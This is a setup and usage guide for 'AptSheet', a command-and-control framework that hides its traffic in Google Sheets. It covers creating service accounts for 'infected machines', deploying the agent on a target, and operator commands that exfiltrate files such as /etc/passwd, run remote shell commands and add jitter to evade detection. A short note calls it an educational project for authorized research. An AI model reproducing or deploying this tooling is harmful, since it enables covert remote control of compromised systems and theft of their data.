# AptSheet Setup Guide

Complete setup instructions for the AptSheet C2 framework.

## Prerequisites

- Python 3.8 or higher
- Google Cloud Platform account
- Git (for version control)

## 1. Google Cloud Setup (Infrastructure - Matisse)

### Create a GCP Project

1. Go to [Google Cloud Console](https://console.cloud.google.com/)
2. Create a new project: "aptsheet-c2"
3. Note the Project ID

### Enable Google Sheets API

1. In GCP Console, go to "APIs & Services" → "Library"
2. Search for "Google Sheets API"
3. Click "Enable"

### Create Service Accounts

You need TWO service accounts:
- **Agent Service Account**: Limited write-only access (for infected machines)
- **C2 Service Account**: Full read/write access (for operator)

#### Agent Service Account

1. Go to "IAM & Admin" → "Service Accounts"
2. Click "Create Service Account"
3. Name: `aptsheet-agent`
4. Role: None (we'll configure manually)
5. Click "Create and Continue"
6. Click "Done"
7. Click on the created service account
8. Go to "Keys" tab → "Add Key" → "Create New Key"
9. Choose "JSON" → Click "Create"
10. Save as `keys/agent_service_account.json`

#### C2 Service Account

1. Repeat above steps with name: `aptsheet-c2`
2. Save as `keys/c2_service_account.json`

### Create Master Registration Sheet

1. Go to [Google Sheets](https://sheets.google.com/)
2. Create a new spreadsheet
3. Name it: "AptSheet Master Registry"
4. Copy the Sheet ID from the URL:
   ```
   https://docs.google.com/spreadsheets/d/{SHEET_ID}/edit
   ```
5. Share with BOTH service accounts (use the email from JSON files):
   - Agent: Editor access
   - C2: Editor access

## 2. Project Setup

### Clone Repository

```bash
git clone <repository-url>
cd aptsheet
```

### Create Credentials Directory

```bash
mkdir -p keys
```

Move your service account JSON files to the `keys/` directory:
```
keys/
├── agent_service_account.json
└── c2_service_account.json
```

### Install Dependencies

```bash
pip install -r requirements.txt
```

Or install system-wide:
```bash
pip install gspread google-auth google-api-python-client psutil
```

### Configure Environment

Edit `common/config.py` or set environment variables:

```bash
# Set master sheet ID
export APTSHEET_MASTER_ID='your-master-sheet-id'

# Set credentials paths (optional if using default)
export APTSHEET_AGENT_CREDS='keys/agent_service_account.json'
export APTSHEET_C2_CREDS='keys/c2_service_account.json'
```

Or edit directly in `common/config.py`:
```python
MASTER_SHEET_ID = 'your-master-sheet-id-here'
```

## 3. Verify Setup

### Test Agent Credentials

```bash
python agent/registration.py
```

This should:
- Create a new agent sheet
- Register in master sheet
- Output agent ID and sheet ID

### Test C2 Credentials

```bash
python server/cli.py list
```

This should:
- Connect to master sheet
- List any registered agents

## 4. Project Structure

```
aptsheet/
├── common/                  # Shared code
│   ├── config.py            # Configuration
│   ├── utils.py             # Utilities
│   └── sheet_manager.py     # Google Sheets API wrapper
│
├── agent/            # Agent code (Johannes)
│   ├── agent.py             # Main agent executable
│   ├── registration.py      # Auto-registration
│   ├── exfiltration.py      # File exfiltration
│   └── tasking.py           # Command execution
│
├── server/               # C2 server code (Maria)
│   ├── server.py            # C2 daemon
│   ├── cli.py               # Operator CLI
│   ├── agent_session.py     # Agent tracking
│   └── file_reconstructor.py # File reassembly
│
├── keys/             # Service account keys (git-ignored)
│   ├── agent_service_account.json
│   └── c2_service_account.json
│
└── reconstructed/           # Retrieved files (git-ignored)
```

## 5. Usage

### Start C2 Server (Operator)

```bash
python server/server.py
```

This will:
- Monitor master sheet for new agents
- Automatically reconstruct exfiltrated files
- Display agent activity in real-time

### Run Agent (Target Machine)

```bash
# Daemon mode (persistent)
python agent/agent.py

# Single command mode (testing)
python agent/agent.py --once sysinfo

# Unregister (cleanup)
python agent/agent.py --unregister
```

### Use CLI (Operator)

```bash
# List all agents
python server/cli.py list

# Show agent details
python server/cli.py show <agent_id>

# Task agent to download file
python server/cli.py task <agent_id> download /etc/hosts

# Task agent to run command
python server/cli.py task <agent_id> shell "whoami"

# Retrieve files from all agents
python server/cli.py retrieve

# List reconstructed files
python server/cli.py files
```

## 6. Available Commands

### Agent Commands (via C2 tasking)

| Command | Args | Description |
|---------|------|-------------|
| `download` | `/path/to/file` | Exfiltrate a file |
| `shell` | `command` | Execute shell command |
| `sysinfo` | - | Gather system information |
| `ls` / `dir` | `/path` | List directory contents |
| `pwd` | - | Print working directory |

### Example Tasks

```bash
# Download a file
python server/cli.py task abc123 download /etc/passwd

# Run shell command
python server/cli.py task abc123 shell "uname -a"

# Get system info
python server/cli.py task abc123 sysinfo

# List directory
python server/cli.py task abc123 ls /home/user
```

## 7. Testing

### Quick Test Workflow

1. **Start C2 Server** (Terminal 1):
   ```bash
   python server/server.py
   ```

2. **Run Agent** (Terminal 2):
   ```bash
   python agent/agent.py
   ```

3. **Task Agent** (Terminal 3):
   ```bash
   # Create a test file
   echo "Test data" > /tmp/test.txt

   # Get agent ID from C2 server output
   python server/cli.py list

   # Task agent to exfiltrate test file
   python server/cli.py task <agent_id> download /tmp/test.txt
   ```

4. **Check Results**:
   - C2 server should show file reconstruction
   - Check `reconstructed/` directory for output
   - Verify file contents match original

## 8. Troubleshooting

### "Permission denied" on credentials

```bash
chmod 600 keys/*.json
```

### "Sheet not found"

- Verify Sheet ID is correct in `common/config.py`
- Check that service account has been granted access to the sheet
- Share sheet with service account email addresses

### "API quota exceeded"

- Wait 100 seconds for quota reset
- Increase polling intervals in `common/config.py`
- Consider using batch requests for large operations

### Agent won't register

- Check that `MASTER_SHEET_ID` is correct
- Verify agent service account has Editor access to master sheet
- Check credentials path: `keys/agent_service_account.json`

### C2 can't see agents

- Check that C2 service account has access to master sheet
- Verify credentials path: `keys/c2_service_account.json`
- Check master sheet has proper column headers

## 9. Security Notes

⚠️ **This is an educational project for authorized security research only**

- Never commit `keys/*.json` files (already git-ignored)
- Use minimal GCP permissions
- Rotate service account keys regularly
- Monitor API usage in GCP Console
- Test only in authorized environments

## 10. Advanced Configuration

### Environment Variables

```bash
# Master sheet ID
export APTSHEET_MASTER_ID='your-sheet-id'

# Credentials
export APTSHEET_AGENT_CREDS='/custom/path/agent.json'
export APTSHEET_C2_CREDS='/custom/path/c2.json'
```

### Polling Intervals

Edit `common/config.py`:
```python
TASK_POLL_INTERVAL = 10        # Agent task polling (seconds)
HEARTBEAT_INTERVAL = 60        # Agent heartbeat (seconds)
MASTER_POLL_INTERVAL = 30      # C2 master sheet polling (seconds)
AGENT_MONITOR_INTERVAL = 15    # C2 agent monitoring (seconds)
```

### Jitter Configuration

Edit `common/config.py`:
```python
JITTER_MIN = 3.0  # Minimum delay between chunks (seconds)
JITTER_MAX = 7.0  # Maximum delay between chunks (seconds)
```

## 11. Development

### Team Roles

- **Matisse**: Infrastructure, GCP setup, integration
- **Maria**: C2 server development
- **Johannes**: Agent development

### Adding Features

See [ARCHITECTURE.md](ARCHITECTURE.md) for detailed design.

### Running Tests

```bash
pytest tests/
```

(Test suite to be implemented)

## Support

For issues or questions:
- Check [README.md](README.md) for project overview
- Review [ARCHITECTURE.md](ARCHITECTURE.md) for technical details
- Check GitHub issues: `<repository-url>/issues`
